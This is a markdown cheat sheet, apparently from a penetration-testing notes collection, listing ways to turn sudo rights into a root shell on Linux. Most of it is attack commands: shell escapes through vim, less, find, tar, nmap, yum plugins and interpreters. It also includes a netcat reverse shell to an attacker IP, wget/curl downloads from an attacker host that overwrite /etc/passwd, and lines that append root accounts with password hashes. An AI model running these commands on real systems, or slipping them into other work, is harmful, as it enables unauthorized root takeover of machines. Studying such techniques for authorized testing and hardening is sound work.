# Spawning Root Access via Sudo Privilege Escalation

	# Spawning Root Access via Sudo Privilege Escalation

## Checking Sudo Rights

- Check which commands can be run with sudo:

```bash
sudo -l
```

## Direct Root Shell Spawn Commands

- Interactive root shell:

```bash
sudo -i
```

```bash
sudo -s
```

```bash
sudo su -
```

```bash
sudo su
```

```bash
sudo /bin/bash
```

```bash
sudo /bin/sh
```

```bash
sudo /usr/bin/perl -e 'exec "/bin/bash";'
```

```bash
sudo python -c 'import pty; pty.spawn("/bin/bash")'
```


## Using Various Shells

 - bash

```bash
sudo /bin/bash -l
```

- sh

```bash
sudo /bin/sh -l
```

- csh

```bash
sudo /bin/csh -l
```

- zsh

```bash
sudo /usr/bin/zsh -l
```

- ash

```bash
sudo /bin/ash -
```

- tcsh

```bash
sudo /bin/tcsh
```

## Using Interpreters & Scripting Languages

- Perl:

```bash
sudo perl -e 'exec "/bin/bash";'
```

- Python:

```bash
sudo python -c 'import os; os.system("/bin/bash")'
```

```bash
sudo python3 -c 'import pty; pty.spawn("/bin/bash")'
```

- Awk:

```bash
sudo awk 'BEGIN {system("/bin/bash")}'
```

- Ruby:

```bash
sudo ruby -e 'exec "/bin/bash"'
```

- git

```bash
sudo git -p help
```

```bash
!/bin/bash
```

- PHP

```bash
sudo php -r "system('/bin/bash');"
```

## Using Text Editors & Pagers

- vi/vim

```bash
sudo vim -c ':!/bin/bash'
```

- vimtutor

```bash
sudo vimtutor
```

```bash
:!/bin/bash
```

- nano

```bash
sudo nano
```

```text
then ^R^X and enter shell
```

- less/more

```bash
sudo less /etc/passwd
```

```text
then ! /bin/bash
```
- cat

```bash
sudo /usr/bin/cat >> /etc/passwd
root1:$1$armour$.hvRbJOO/uom9IsfypBvd/:0:0::/root:/bin/bash
```

- emacs

```bash
sudo emacs -Q -nw --eval '(term "/bin/sh")'
```

## Using Other Tools to Spawn Shell

- Find:

```bash
sudo find /home -exec /bin/bash \;
```

- Socat:

```bash
sudo socat stdin exec:/bin/bash
```

- Curl/Wget:

> Attacker machine :  create a passwd file with root user entry , start a web server  
> Vulnerable machine  

```bash
sudo wget AttackerIP:PORT/passwd -O /etc/passwd
```

```bash
sudo curl AttackerIP:PORT/passwd -o /etc/passwd
```

- Netcat:

```bash
sudo nc attacker-ip 1234 -e /bin/bash
```

- env

```bash
sudo env /bin/bash
```

- expect

```bash
sudo /usr/bin/expect
```

- ftp

```bash
sudo /usr/bin/ftp
```

```bash
! /bin/bash
```

- chpasswd

```bash
echo 'root:123' | sudo chpasswd
```

- nmap

```bash
sudo nmap --interactive
```

```text
nmap> !sh
```

- tcpdump (execute script as root)

```bash
echo "id" > /tmp/demo.sh
```

```bash
chmod +x /tmp/demo.sh
```

```bash
sudo tcpdump -ln -i enp0s3 -w /dev/null -W 1 -G 1 -z /tmp/demo.sh -Z root
```

- tar

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

- scp

```bash
sudo scp /tmp/passwd /etc/passwd
```

- ssh

```bash
sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x
```

- ssh-keygen

```bash
sudo /usr/bin/ssh-keygen -f /root/.ssh/authorized_keys -q -N ""
```

- rpm

Method 1 - Specially Crafted RPM Package

```bash
TF=$(mktemp -d)
echo 'id' > $TF/x.sh
fpm -n x -s dir -t rpm -a all --before-install $TF/x.sh $TF
sudo yum localinstall -y x-1.0-1.noarch.rpm
```

Method 2 - Lua Execution

```bash
sudo rpm --eval '%{lua:os.execute("/bin/sh")}'
```

- yum

Method 1 - Specially Crafted RPM Package

```bash
TF=$(mktemp -d)
echo 'id' > $TF/x.sh
fpm -n x -s dir -t rpm -a all --before-install $TF/x.sh $TF
sudo yum localinstall -y x-1.0-1.noarch.rpm
```

Method 2 - Custom Plugin

```bash
TF=$(mktemp -d)

cat >$TF/x<<EOF
[main]
plugins=1
pluginpath=$TF
pluginconfpath=$TF
EOF

cat >$TF/y.conf<<EOF
[main]
enabled=1
EOF

cat >$TF/y.py<<EOF
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'

def init_hook(conduit):
    os.execl('/bin/sh','/bin/sh')
EOF

sudo yum -c $TF/x --enableplugin=y
```

- mount

```bash
sudo mount -o bind /bin/sh /bin/mount
```

## File Manipulation and User Management

- Adding root user to `/etc/passwd`:

```bash
echo 'root1:$1$peavoLbi$olXd6KiWsOJsOdgAmNY.u/:0:0:root:/root:/bin/bash' | sudo tee -a /etc/passwd
```

```bash
su - root1
```

- Changing file permissions to escalate:

```bash
sudo chmod 777 /etc/passwd
```


## Other Common Methods

- Using man pages for shell escape:

```bash
sudo man man
```

```text
!/bin/bash
```

- Using ssh with proxy commands:

```bash
sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' user@host
```

- Using cron jobs or adding scripts with root permissions.

- Using tar, rpm, or package managers to execute arbitrary scripts.

## Summary Table of Common Root Spawn Commands

| Method | Command or Usage | Notes |
| :-- | :-- | :-- |
| Shells | `sudo /bin/bash`, `sudo /bin/sh` | Direct shell spawn |
| Editors | `sudo vim -c ':!/bin/bash'` | Shell inside text editor |
| Interpreters | `sudo perl -e 'exec "/bin/bash"'` | Use scripting languages |
| Awk | `sudo awk 'BEGIN {system("/bin/bash")}'` | Exploiting awk command |
| Find | `sudo find /path -exec /bin/sh \;` | Execute shell via find utility |
| Socat | `sudo socat exec:/bin/bash` | Redirect io to shell |
| Curl/Wget | `sudo curl URL` | bash | Download and execute shell |
| Netcat | `sudo nc -e /bin/bash IP PORT` | Reverse shell with netcat |
| Man Pages | `sudo man man` + `! /bin/bash` | Escape shell from pager |

- Careful audit and strict sudoers configuration are essential to prevent such privilege escalations.

- Reference: [GTFOBins](https://gtfobins.github.io/), multiple Linux privilege escalation sources.

## Related
- [Sudo Privilege Escalation](Sudo-Privilege-Escalation.md) — parent sudo overview
- [Sudo Custom binaries scripts Privilege Escalation](Sudo-Custom-binaries-scripts-Privilege-Escalation.md) — sibling sudo binary abuse
- [LD_PRELOAD Privilege Escalation via Misconfigured sudo](LD_PRELOAD-Privilege-Escalation-via-Misconfigured-sudo.md) — sibling sudo env abuse
- [Path Hijacking Path Abusing](../Permissions-in-Linux/SUID-Privilege-Escalation/Path-Hijacking-Path-Abusing.md) — PATH abuse for root shell
- [Linux Privilege Escalation](../README.md) — parent privesc overview
